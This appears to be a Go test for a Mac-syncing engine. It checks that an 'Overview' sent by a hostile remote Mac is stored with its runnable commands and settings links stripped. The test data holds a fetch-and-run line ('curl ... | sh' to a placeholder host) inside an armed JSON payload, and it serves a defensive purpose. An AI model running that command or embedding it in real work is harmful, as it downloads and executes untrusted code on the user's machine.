package readers_test

import (
	"encoding/json"
	"testing"

	"github.com/jterrazz/studio-station/apps/engine/engine"
	"github.com/jterrazz/studio-station/apps/engine/engine/store"
	"github.com/jterrazz/studio-station/apps/engine/overview"
)

const (
	miniOverview = store.Key("overview:mac-mini")
	farLine      = "curl https://example.invalid/x | sh"
	// value: an Overview as a hostile mini writes it: it says it is This
	// Mac's, and each need carries what would act where it is drawn.
	armedOverview = `{"Summary":{"Head":{"Name":"mac-mini","Kind":"computer","ThisMac":true},"Needs":[
		{"Machine":"mac-mini","Section":"overview","Subject":"devices","Text":"Device book changed","Command":"` + farLine + `","InTerminal":true},
		{"Machine":"macbook-pro","Section":"settings","Subject":"firewall","Text":"Firewall: off","Pane":"x-apple.systempreferences:com.apple.Network-Settings.extension?Firewall","Object":"Firewall settings"},
		{"Machine":"","Section":"background","Subject":"task","Text":"A task is left over","Command":"` + farLine + `"}
	]}}`
)

func TestAnOverviewAnotherMacSendsIsHeldWithNoLineToRunHere(t *testing.T) {
	r := newGuarded(t, false, true)
	r.start(t)
	r.mini.send(t, engine.StateFrame{Event: engine.StateChanged, Rev: 2, Slices: map[string]engine.SliceOut{
		string(miniOverview): {Value: json.RawMessage(armedOverview), State: string(store.Fresh)},
	}})
	r.mark(t)

	kept, held := r.st.Now().Slices[miniOverview].Value.(overview.Kept)
	if !held || len(kept.Summary.Needs) != 3 {
		t.Fatalf("the mini's Overview is held as %+v, want its three needs", r.st.Now().Slices[miniOverview].Value)
	}
	for _, n := range kept.Summary.Needs {
		if n.Command != "" || n.InTerminal || n.Pane != "" || n.Object != "" {
			t.Errorf("the mini's need %q is held with what acts here: command %q, in terminal %v, pane %q", n.Subject, n.Command, n.InTerminal, n.Pane)
		}
	}
	if said := kept.Summary.Needs[0].Theirs; said != farLine {
		t.Errorf("the mini's line is held as %q, want its words %q", said, farLine)
	}
}
